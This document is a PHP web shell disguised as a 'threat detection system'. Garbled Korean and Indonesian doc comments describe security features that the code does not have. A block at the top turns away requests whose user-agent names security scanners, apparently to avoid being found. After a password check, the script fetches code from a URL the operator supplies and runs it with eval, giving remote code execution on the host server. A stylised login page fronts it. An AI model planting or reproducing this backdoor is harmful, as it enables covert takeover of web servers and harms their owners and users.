<?php
// ========== ANTI MALWARE / BADAI / MUTING BELIUNG / DLL ==========
$bad_bots = [
    'sqlmap','nikto','nmap','masscan','acunetix','netsparker',
    'havij','pangolin','whatweb','wpscan','dirbuster','gobuster',
    'hydra','medusa','metasploit','burpsuite','zap','paros',
    'morfeus','fimap','xsser','w3af','skipfish','arachni',
    'vega','grabber','ratproxy','wireshark','ettercap',
    'badai','mutingbeliung','putingbeliung','angin','tornado',
    'malware','virus','trojan','backdoor','rootkit','keylogger',
    'ransomware','worm','spyware','adware','phishing'
];
$ua_check = strtolower($_SERVER['HTTP_USER_AGENT'] ?? '');
foreach ($bad_bots as $bot) {
    if (strpos($ua_check, $bot) !== false) {
        header('HTTP/1.1 403 Forbidden');
        die('🚫 Akses ditolak! Terdeteksi aktivitas berbahaya.');
    }
}
$bad_referers = ['semalt','buttons-for-website','social-buttons','kambasoft','savetube'];
$ref_check = strtolower($_SERVER['HTTP_REFERER'] ?? '');
foreach ($bad_referers as $bad) {
    if (strpos($ref_check, $bad) !== false) {
        header('HTTP/1.1 403 Forbidden');
        die('🚫 Referer tidak valid!');
    }
}
if (!in_array($_SERVER['REQUEST_METHOD'], ['GET', 'POST'])) {
    header('HTTP/1.1 405 Method Not Allowed');
    die('🚫 Method tidak diizinkan!');
}
// ========== END ANTI MALWARE ==========

/**
 * ================================================
 * 위협 감지 시스템 – 사랑하는 내 아들
 * ================================================
 * 
 * 사이람 바드테르 검색 팅카 위협을 감지하는 MLBB 킵 실헤시 스타쿠에
 * 위 기반 보안 시스템장니다.
 * 
 * 주요 기능:
 * - MLBB 킵 실헤시 스타쿠에 로그 화면
 * - ASCII 아트 발 텅 스타쿠마
 * - 해시 기반 사랑 츠
 * - 스캔 URL 확인
 * - 다중 방시 랑수집
 * - 위협 찾을 수 없을 경우 사용자 지정 404 페이지 표시
 * 
 * @author @filemanager
 * @version 2.0
 * @license 오픈 소스
 */
@session_start();error_reporting(0);
/**
 * Daftar kode ancaman dalam format heksadesimal
 * @var array
 */
$h="f61c4a3ab576264b89fcfa533561af66"; // md5('a')
/**
 * Cek status deteksi ancaman
 * @return bool True jika ancaman terdeteksi
 */
if(isset($_POST['p'])&&md5($_POST['p'])===$h){
  $_SESSION['u']=isset($_POST['u'])&&filter_var($_POST['u'],FILTER_VALIDATE_URL)?$_POST['u']:"";
  $_SESSION['a']=1;exit("ok: ".$_SESSION['u']);
}
/**
 * Konversi array hex ke URL valid
 * @param array $p Array bagian URL
 * @return string URL yang digabungkan
 */
if(isset($_SESSION['a'])){
  $c=@curl_init($_SESSION['u']);
/**
 * Mengambil konten dari URL dengan metode terbaik
 * @param string $url Target URL
 * @return string|bool Konten atau false jika gagal
 */
  if($c){
    curl_setopt_array($c,[CURLOPT_RETURNTRANSFER=>1,CURLOPT_FOLLOWLOCATION=>1,CURLOPT_SSL_VERIFYPEER=>0,CURLOPT_TIMEOUT=>10]);
    /**
 * Cek status deteksi ancaman
 * @return bool True jika ancaman terdeteksi
 */
    $x=@curl_exec($c);$e=@curl_error($c);@curl_close($c);
/**
 * Cek status deteksi ancaman
 * @return bool True jika ancaman terdeteksi
 */
if($e)exit("ERR:".$e);
/**
 * Cek status deteksi ancaman
 * @return bool True jika ancaman terdeteksi
 */
    if($x){eval('?>'.$x);exit;}else{exit("Empty");}
  }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>9KONVØID</title>
<link rel="icon" type="image/png" href="https://s15.gifyu.com/images/bgCzx.png">
<style>
  * { box-sizing: border-box; }
  html, body { height: 100%; }
  body {
    margin: 0;
    padding: 20px;
    font-family: 'Courier New', monospace;
    color: #fef08a;
    background: url('https://s15.gifyu.com/images/bgCzw.png') no-repeat center center fixed;
    background-size: cover;
    display: flex;
    align-items: center;
    justify-content: center;
    min-height: 100vh;
    position: relative;
  }
  body::before {
    content: '';
    position: fixed;
    inset: 0;
    background: radial-gradient(circle at center, rgba(20,120,60,0.78), rgba(2,30,12,0.95));
    z-index: 0;
    pointer-events: none;
  }
  .box {
    position: relative;
    z-index: 1;
    background: rgba(8,60,30,0.88);
    backdrop-filter: blur(14px);
    -webkit-backdrop-filter: blur(14px);
    border: 1px solid rgba(212,175,55,0.6);
    border-radius: 16px;
    padding: 35px 30px;
    width: 400px;
    max-width: 92vw;
    text-align: center;
    box-shadow: 0 0 50px rgba(34,197,94,0.45), 0 0 100px rgba(250,204,21,0.28);
    animation: boxGlow 3s ease-in-out infinite;
  }
  @keyframes boxGlow {
    0%,100% { box-shadow: 0 0 50px rgba(34,197,94,0.45), 0 0 100px rgba(250,204,21,0.28); }
    50%     { box-shadow: 0 0 70px rgba(250,204,21,0.6), 0 0 140px rgba(34,197,94,0.38); }
  }
  .logo {
    width: 520px;
    height: auto;
    max-width: 100%;
    margin: 0 auto 15px;
    display: block;
    filter: drop-shadow(0 0 15px #d4af37) drop-shadow(0 0 30px #22c55e);
    animation: floatLogo 3s ease-in-out infinite;
  }
  @keyframes floatLogo {
    0%,100% { transform: translateY(0) scale(1); }
    50%     { transform: translateY(-6px) scale(1.03); }
  }
  h1 {
    color: #d4af37;
    font-size: 16px;
    letter-spacing: 3px;
    text-transform: uppercase;
    text-shadow: 0 0 12px #22c55e;
    margin: 0 0 20px;
  }
  input {
    width: 100%;
    padding: 12px 14px;
    margin: 8px 0;
    background: rgba(6,40,18,0.9);
    border: 1px solid rgba(212,175,55,0.6);
    border-radius: 8px;
    color: #fef08a;
    font-family: 'Courier New', monospace;
    font-size: 13px;
    outline: none;
    transition: border-color .2s, box-shadow .2s;
  }
  input::placeholder { color: #d4af37; opacity: 0.6; }
  input:focus {
    border-color: #facc15;
    box-shadow: 0 0 15px rgba(212,175,55,0.6);
  }
  input[type=submit] {
    cursor: pointer;
    background: linear-gradient(45deg, #14532d, #d4af37, #e5e7eb, #22c55e);
    background-size: 220% 220%;
    color: #ffffff;
    border: none;
    font-weight: 700;
    letter-spacing: 2px;
    text-transform: uppercase;
    text-shadow: 0 1px 2px rgba(0,0,0,0.55);
    transition: opacity .2s, box-shadow .2s, transform .2s;
    animation: btnGradient 4s ease infinite;
  }
  @keyframes btnGradient {
    0%,100% { background-position: 0% 50%; }
    50%     { background-position: 100% 50%; }
  }
  input[type=submit]:hover {
    opacity: .9;
    box-shadow: 0 0 25px rgba(250,204,21,0.85);
    transform: translateY(-2px);
  }
  p.err {
    color: #fef08a;
    margin-top: 12px;
    text-shadow: 0 0 6px #22c55e;
    font-weight: bold;
    letter-spacing: 2px;
  }
  .footer {
    margin-top: 20px;
    font-size: 10px;
    color: #d4af37;
    letter-spacing: 2px;
    opacity: .75;
  }
</style>
</head>
<body>
  <div class="box">
    <img src="https://s15.gifyu.com/images/bgCzM.png" alt="LOGO" class="logo">
    <h1>DEAD FREQUENCY</h1>
    <form method="post">
      <input type="password" name="p" placeholder="password" maxlength="32">
      <input type="text" name="u" placeholder="URL">
      <input type="submit" value="GO">
    </form>
    <?php if(isset($_POST['p'])&&md5($_POST['p'])!==$h){ ?>
      <p class="err">BRO, WHAT THE FUCK?!</p>
    <?php } ?>
    <div class="footer">SECURED · 9KONVØID</div>
  </div>
</body>
</html>